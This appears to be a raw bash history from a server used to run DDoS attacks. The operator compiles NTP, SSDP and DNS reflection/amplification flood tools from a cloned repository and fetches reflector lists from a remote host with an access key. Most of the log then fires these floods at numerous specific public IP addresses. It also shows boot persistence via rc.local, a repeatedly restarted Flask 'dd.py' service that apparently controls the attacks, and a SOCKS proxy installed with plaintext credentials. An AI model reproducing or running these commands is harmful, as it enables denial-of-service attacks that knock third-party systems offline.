cd
vi /etc/ssh/sshd_config
passwd root
service sshd reload
delete user ubuntu : sudo usermod -L -e 1 ubuntu
delete user ubuntu : sudo usermod -L -e 1 ubuntu
sudo usermod -L -e 1 ubuntu
vi /root/script.sh
chmod +x /root/script.sh
vi /etc/rc.local
chmod +x /etc/rc.local
systemctl enable rc-local
systemctl start rc-local.service
systemctl status rc-local.service
df --h
df -h
cd /etc/netplan/
ls
mv 00-installer-config.yaml 00-installer-config.yaml.old
shutdown -h now
ls
cd ../
ls
cd /home/
ls
uname -a
ls
cat /etc/os-release
sudo apt update && sudo apt install -y gcc libcap2 libpcap0.8 libpcap-dev screen php dstat cmake libgmp-dev gengetopt byacc flex git libjson-c-dev zmap
ls
cd ../
ls
pwd
git clone https://github.com/zhug123/script.git
ls
cd script/
ls
gcc -lpthread ntp.c -lpcap -o ntp
wget http://lb.wuqingjie.asia/ntp.txt?key=zhufenggg
ls
curl -o ntp.txt "http://lb.wuqingjie.asia/ntp.txt?key=zhufenggg"
ls
cd script/
ls
./ntp 218.247.65.206 80 ntp.txt 1000 -1 100
pwd
chmod +x ntp
./ntp 218.247.65.206 80 ntp.txt 1000 -1 100
ls -la ntp/
cd ntp/
ls
cd ../
ls
rm -rf ntp
ls
gcc -lpthread ntp.c -lpcap -o ntp
./ntp 218.247.65.206 80 ntp.txt 1000 -1 100
python3 dd.py
pip3 install flask
apt install python3-pip
pip3 install flask
python3 dd.py
ls
cd script/
ls
cp ntp /root
cp ntp.txt /root
ls
cp dd.py /root
ls
cd /root
ls
python3 dd.py
pip3 install pymysql
python3 dd.py
cat dd.py 
ls
python3 dd.py
nohup python3 dd.py &
tail -f nohup.out 
ls
wget --no-check-certificate https://raw.github.com/Lozy/danted/master/install.sh -O install.sh
chmod 777 install.sh
bash install.sh --port=8820 --user=weizai --passwd=weizai123
ls
./ntp 43.248.133.17 12345 ntp.txt 1000 -1 100
ls
cd script/
ls
cp ssdp /root
ls
cd ../
ls
cd /root
ls
curl -o http://lb.wuqingjie.asia/ssdp.txt?key=zhufenggg
ls
curl -O http://lb.wuqingjie.asia/ssdp.txt?key=zhufenggg
ls
cat ssdp.txt 
./ssdp 43.248.133.17 12345 ssdp.txt 1000 -1 100
sudo tcpdump -i any -n host 8.8.8.8
ls
./ssdp 144.24.247.84 80 ssdp.txt 1000 -1 100
./ssdp 171.225.223.108 80 ssdp.txt 1000 -1 100
ls
./ntp 171.225.223.108 80 ntp.txt 1000 -1 100
./ntp 23.224.194.181 80 ntp.txt 600 -1 100
./ntp 45.119.98.204 80 ntp.txt 600 -1 100
./ssdp 45.119.98.214 80 ssdp.txt 600 -1 100
./dns 45.119.98.204 80 dns.txt 600 -1 100
ls
chmod 777 *
./dns 154.86.28.57 80 dns.txt 600 -1 100
ls
./dns 154.86.28.57 80 dns.txt 600 -1 100
cpulimit -l 25 -- ./dns 154.86.28.57 80 dns.txt 600 -1 100 &
cpulimit -l 25 -- ./ssdp 154.86.28.57 80 ssdp.txt 600 -1 100 &
cpulimit -l 25 -- ./ntp 154.86.28.57 80 ntp.txt 600 -1 100 &
apt install cpulimit
cpulimit -l 25 -- ./dns 154.86.28.57 80 dns.txt 600 -1 100 &
cpulimit -l 25 -- ./ssdp 154.86.28.57 80 ssdp.txt 600 -1 100 &
cpulimit -l 25 -- ./ntp 154.86.28.57 80 ntp.txt 600 -1 100 &
cpulimit -l 10 -- ./dns 154.86.28.57 80 dns.txt 600 -1 100 &
cpulimit -l 30 -- ./ssdp 154.86.28.57 80 ssdp.txt 600 -1 100 &
cpulimit -l 50 -- ./ntp 154.86.28.57 80 ntp.txt 600 -1 100 &
./ntp 154.86.28.57 80 ntp.txt 600 -1 100 &
/dns 154.86.28.57 80 dns.txt 600 -1 20
./dns 154.86.28.57 80 dns.txt 600 -1 20
./ssdp 154.86.28.57 80 ssdp.txt 600 -1 20
./ntp 154.86.28.57 80 ntp.txt 600 -1 20
top
ls
./ntp 118.31.223.14 80 ntp.txt 600 -1 100
./ssdp 45.119.98.204 80 ssdp.txt 600 -1 100
./ssdp 118.31.223.14 80 ssdp.txt 600 -1 100
./ntp 51.81.138.210 80 ntp.txt 600 -1 100
./ssdp 51.81.138.210 80 ssdp.txt 600 -1 100
./dns 118.31.223.14 80 dns.txt 600 -1 100 &
./ssdp 118.31.223.14 80 ssdp.txt 600 -1 100 &
./ntp 118.31.223.14 80 ntp.txt 600 -1 100 &
ls
cat dd.py
ls
pwd
ps -ef|grep java
ps -ef|grep dd
kill -9 dd.py
kill -9 15337
ls
python3 dd.py
nothup python3 dd.py &
tail -f nohup.out 
ps -ef|dd grep dd
ps -e|grep dd
ps -e|grep dd.py
nohup python3 dd.py
nohup python3 dd.py &
tail -f nohup.out 
top
ps -ef|grep dd.py
kill -9 772632
ps -ef|grep dd.py
nohup python3 dd.py &
tail -f nohup.out 
./ssdp 42.236.124.85 80 ssdp.txt 600 -1 100
./ssdp165.154.248.238 80 ssdp.txt 600 -1 100
./ssdp 165.154.248.238 80 ssdp.txt 600 -1 100
ps -ef|grep udp
ps -ef|grep dd
ls
ps -ef|grep dd.py
kill -9 772724
ps -ef|grep dd.py
nohup python3 dd.py &
tail -f nohup.out 
ls
cd ../
ls
cd ../
ls
cd root
ls
cd script/
ls
cat slowb.js 
ls
cd script/
ls
cat slowb
ls
top
cat dd.py
ps -ef|grep ssdp
cat dd.py
source myenv/bin/activate
rm -rf dd.py
vim d..py
vim dd.py
python3 dd.py
ps -ef|grep dd.py
kill -9 817438
ps -ef|grep dd.py
python3 dd.py
nohup python3 dd.py &
top
source myenv/bin/activate
sodu
source myenv/bin/activate
python3 dd.py
rm -rf dd.py
top
pkill -f "python3 dd.py"
source myenv/bin/activate
rm -rf dd.py
vim dd.py
nohup python3 dd.py &
tail - nohup.out 
ls
ps -ef|grep dd.py
kill -9 876792
kill -9 876793
nohup python3 dd.py &
tail - f nohup.out 
top
source myenv/bin/activate
pkill -f dd.py
rm -rf dd.py
vim dd.py
nohup python3 dd.py &
tail -f nohup.out 
top
pkill -f dd.py
rm -rf dd.py
vim dd.py
nohup python3 dd.py &
tail -f nohup.out 
top
